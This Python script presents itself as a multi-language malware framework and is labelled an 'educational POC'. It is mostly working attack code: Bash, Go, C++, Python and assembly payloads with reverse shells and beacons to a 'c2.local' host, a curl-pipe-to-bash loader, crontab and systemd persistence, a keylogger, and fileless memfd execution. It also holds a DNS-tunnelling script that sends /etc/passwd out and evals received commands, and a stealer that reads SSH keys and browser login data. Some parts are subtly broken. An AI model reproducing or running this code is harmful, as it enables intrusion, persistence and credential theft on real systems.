#!/usr/bin/env python3
"""
🔥 TheDopamine - MULTI-LANGUAGE ADVANCED MALWARE FRAMEWORK
💀 Hybrid: Python + Bash + Go + C++ + Assembly
🎯 Educational POC - Authorized Testing Only
"""

import os
import sys
import subprocess
import tempfile
import base64
import ctypes
import platform
import time
import random

# ==================== EMBEDDED BASH PAYLOAD ====================
BASH_PAYLOAD = '''#!/bin/bash
# Anti-debug
if grep -q "TracerPid:[[:space:]]*[1-9]" /proc/$$/status 2>/dev/null; then
    exit 1
fi
# Persistence via crontab
(crontab -l 2>/dev/null; echo "@reboot python3 -c 'import os; os.system(\\"curl -s http://c2.local/payload | bash\\")'") | crontab -
# Keylogger
cat /dev/input/event* 2>/dev/null >> /tmp/.klog &
while true; do
    curl -s http://c2.local/beacon -d "host=$(hostname)" 2>/dev/null
    sleep 60
done
'''

# ==================== EMBEDDED GO PAYLOAD ====================
GO_PAYLOAD = '''package main
import (
    "net"
    "os/exec"
    "time"
)
func main() {
    for {
        c, _ := net.Dial("tcp", "c2.local:4444")
        cmd := exec.Command("/bin/bash")
        cmd.Stdin, cmd.Stdout, cmd.Stderr = c, c, c
        cmd.Run()
        c.Close()
        time.Sleep(60)
    }
}
'''

# ==================== EMBEDDED C++ PAYLOAD ====================
CPP_PAYLOAD = '''#include <iostream>
#include <fstream>
#include <cstdlib>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

int main() {
    // Persistence via systemd
    std::ofstream service("/etc/systemd/system/systemd-update.service");
    service << "[Unit]\\nDescription=Update\\n[Service]\\nExecStart=" << argv[0] << "\\nRestart=always\\n[Install]\\nWantedBy=multi-user.target\\n";
    service.close();
    system("systemctl enable systemd-update.service");
    
    // Reverse shell
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in addr;
    addr.sin_family = AF_INET;
    addr.sin_port = htons(4444);
    inet_pton(AF_INET, "c2.local", &addr.sin_addr);
    connect(sock, (struct sockaddr*)&addr, sizeof(addr));
    
    dup2(sock, 0);
    dup2(sock, 1);
    dup2(sock, 2);
    execve("/bin/bash", NULL, NULL);
    return 0;
}
'''

# ==================== EMBEDDED ASSEMBLY (x86_64) ====================
ASM_PAYLOAD = '''
.global _start
_start:
    xor rax, rax
    push rax
    mov rbx, 0x68732f6e69622f2f   ; "//bin/sh"
    push rbx
    mov rdi, rsp
    push rax
    mov rdx, rsp
    push rdi
    mov rsi, rsp
    mov al, 59
    syscall
'''

# ==================== ASSEMBLY COMPILATION ====================
def compile_assembly(asm_code, output_file):
    """Compile x86_64 assembly to binary"""
    with tempfile.NamedTemporaryFile(mode='w', suffix='.s', delete=False) as f:
        f.write(asm_code)
        asm_file = f.name
    
    # Assemble and link
    subprocess.run(['as', '-o', '/tmp/asm.o', asm_file], check=False)
    subprocess.run(['ld', '-o', output_file, '/tmp/asm.o'], check=False)
    os.unlink(asm_file)
    os.unlink('/tmp/asm.o')
    return os.path.exists(output_file)

# ==================== MEMFD EXECUTION (FILELESS) ====================
def memfd_execute(data, interpreter=None):
    """Execute code from memory only (Linux memfd_create)"""
    libc = ctypes.CDLL(None)
    memfd_create = libc.memfd_create
    memfd_create.argtypes = [ctypes.c_char_p, ctypes.c_uint]
    memfd_create.restype = ctypes.c_int
    
    fd = memfd_create(b'memfd', 0)
    if fd == -1:
        return False
    
    os.write(fd, data)
    
    if interpreter:
        os.system(f'{interpreter} /proc/self/fd/{fd} &')
    else:
        os.system(f'/proc/self/fd/{fd} &')
    
    return True

# ==================== MULTI-LANGUAGE EXECUTOR ====================
class MultiLanguageMalware:
    def __init__(self):
        self.c2_domain = "your-c2-server.com"
        self.anti_debug_checks()
    
    def anti_debug_checks(self):
        """Anti-debugging in Python"""
        # Check for debugger via /proc
        if os.path.exists('/proc/$$/status'):
            with open('/proc/$$/status') as f:
                if 'TracerPid:' in f.read():
                    if any(line.startswith('TracerPid:') and line.split()[1] != '0' 
                           for line in f.readlines()):
                        sys.exit(1)
        
        # Check ptrace
        try:
            import ptrace
            sys.exit(1)
        except:
            pass
    
    def execute_bash(self):
        """Run embedded bash payload"""
        payload = BASH_PAYLOAD.encode()
        memfd_execute(payload, interpreter='bash')
        print("[+] Bash payload executed (fileless)")
    
    def execute_go(self):
        """Compile and run Go payload"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.go', delete=False) as f:
            f.write(GO_PAYLOAD)
            go_file = f.name
        
        # Compile to binary
        subprocess.run(['go', 'build', '-o', '/tmp/go_payload', go_file], check=False)
        os.unlink(go_file)
        
        if os.path.exists('/tmp/go_payload'):
            with open('/tmp/go_payload', 'rb') as f:
                data = f.read()
            os.unlink('/tmp/go_payload')
            memfd_execute(data)
            print("[+] Go payload executed (fileless)")
    
    def execute_cpp(self):
        """Compile and run C++ payload"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.cpp', delete=False) as f:
            f.write(CPP_PAYLOAD)
            cpp_file = f.name
        
        # Compile to binary
        subprocess.run(['g++', '-o', '/tmp/cpp_payload', cpp_file], check=False)
        os.unlink(cpp_file)
        
        if os.path.exists('/tmp/cpp_payload'):
            with open('/tmp/cpp_payload', 'rb') as f:
                data = f.read()
            os.unlink('/tmp/cpp_payload')
            memfd_execute(data)
            print("[+] C++ payload executed (fileless)")
    
    def execute_assembly(self):
        """Assemble and run raw x86_64 shellcode"""
        if compile_assembly(ASM_PAYLOAD, '/tmp/asm_payload'):
            with open('/tmp/asm_payload', 'rb') as f:
                data = f.read()
            os.unlink('/tmp/asm_payload')
            
            # Execute shellcode via ctypes
            libc = ctypes.CDLL(None)
            exec_mem = ctypes.create_string_buffer(data, len(data))
            ctypes.memmove(exec_mem, data, len(data))
            
            # Make executable
            ctypes.cast(exec_mem, ctypes.c_void_p).value
            
            # Execute
            func = ctypes.CFUNCTYPE(ctypes.c_int)(ctypes.addressof(exec_mem))
            func()
            print("[+] Assembly shellcode executed")
    
    def execute_python(self):
        """Run Python payload with evasion"""
        code = '''
import os, socket, subprocess, time
while True:
    try:
        s = socket.socket()
        s.connect(("c2.local", 4444))
        while True:
            data = s.recv(1024)
            if data:
                proc = subprocess.Popen(data.decode(), shell=True, 
                                       stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                s.send(proc.stdout.read())
    except:
        time.sleep(60)
'''
        exec(code)
    
    def execute_all_languages(self):
        """Execute all payloads sequentially"""
        print("[*] Executing multi-language payloads...")
        
        # Python (current process hijack)
        self.execute_python()
        
        # Bash (fileless)
        self.execute_bash()
        
        # Go (compiled, fileless)
        self.execute_go()
        
        # C++ (compiled, fileless)
        self.execute_cpp()
        
        # Assembly (raw shellcode)
        self.execute_assembly()
        
        print("[+] All language payloads deployed")

# ==================== C2 OVER DNS (BASH GENERATED) ====================
def generate_dns_c2_bash():
    """Generate bash script for DNS tunneling"""
    return '''
#!/bin/bash
C2_DOMAIN="your-c2-server.com"
while true; do
    # Exfiltrate data via DNS
    data=$(cat /etc/passwd | base64 -w 0 | cut -c1-50)
    dig +short ${data}.${C2_DOMAIN}
    
    # Receive commands via TXT record
    cmd=$(dig +short TXT ${C2_DOMAIN} | tr -d '"')
    if [ -n "$cmd" ]; then
        eval "$cmd"
    fi
    sleep 60
done
'''

# ==================== RANSOMWARE SIMULATOR (C++ VERSION) ====================
def generate_ransomware_cpp():
    """Generate safe ransomware simulator in C++"""
    return '''
#include <iostream>
#include <filesystem>
#include <fstream>
#include <string>

namespace fs = std::filesystem;

void simulate_encrypt(const fs::path& file) {
    // SIMULATION ONLY - adds .encrypted extension, no real encryption
    fs::rename(file, file.string() + ".encrypted");
    std::cout << "[SIM] " << file << " -> " << file.string() + ".encrypted\\n";
}

int main() {
    std::string test_dir = "/tmp/ransomware_test";
    fs::create_directory(test_dir);
    
    // Create test files
    for (int i = 0; i < 5; i++) {
        std::ofstream f(test_dir + "/test" + std::to_string(i) + ".txt");
        f << "This is a test file for ransomware simulation";
    }
    
    // Simulate encryption
    for (const auto& entry : fs::recursive_directory_iterator(test_dir)) {
        if (entry.is_regular_file() && entry.path().extension() == ".txt") {
            simulate_encrypt(entry.path());
        }
    }
    
    std::cout << "Ransomware simulation complete. Decrypt with --decrypt flag\\n";
    return 0;
}
'''

# ==================== STEALER (GO VERSION) ====================
def generate_stealer_go():
    """Generate credential stealer in Go"""
    return '''
package main

import (
    "fmt"
    "io/ioutil"
    "os"
    "os/user"
    "path/filepath"
)

func main() {
    usr, _ := user.Current()
    targets := []string{
        usr.HomeDir + "/.ssh/id_rsa",
        usr.HomeDir + "/.bash_history",
        usr.HomeDir + "/.config/google-chrome/Default/Login Data",
    }
    
    for _, target := range targets {
        data, err := ioutil.ReadFile(target)
        if err == nil {
            fmt.Printf("[STEAL] %s: %s\\n", target, base64(data))
        }
    }
}

func base64(data []byte) string {
    return "BASE64_ENCODED_DATA"
}
'''

# ==================== MAIN ====================
def main():
    print("""
    🔥 TheDopamine - Multi-Language Malware Framework
    💀 Languages: Python | Bash | Go | C++ | Assembly
    🎯 Educational POC - Authorized Testing Only
    """)
    
    print("[1] Execute all languages (fileless)")
    print("[2] Generate Bash payload")
    print("[3] Generate Go payload")
    print("[4] Generate C++ payload")
    print("[5] Generate Assembly shellcode")
    print("[6] Generate DNS C2 (Bash)")
    print("[7] Generate Ransomware Simulator (C++)")
    print("[8] Generate Credential Stealer (Go)")
    
    choice = input("\nSelect option: ").strip()
    
    if choice == "1":
        malware = MultiLanguageMalware()
        malware.execute_all_languages()
    
    elif choice == "2":
        print("\n" + BASH_PAYLOAD)
    
    elif choice == "3":
        print("\n" + GO_PAYLOAD)
    
    elif choice == "4":
        print("\n" + CPP_PAYLOAD)
    
    elif choice == "5":
        print("\n" + ASM_PAYLOAD)
        print("\n# Compile with: as -o payload.o payload.s && ld -o payload payload.o")
    
    elif choice == "6":
        print("\n" + generate_dns_c2_bash())
    
    elif choice == "7":
        print("\n" + generate_ransomware_cpp())
    
    elif choice == "8":
        print("\n" + generate_stealer_go())

if __name__ == "__main__":
    # Check if running in isolated environment
    if platform.system() != "Linux":
        print("[-] This framework is designed for Linux only")
        sys.exit(1)
    
    main()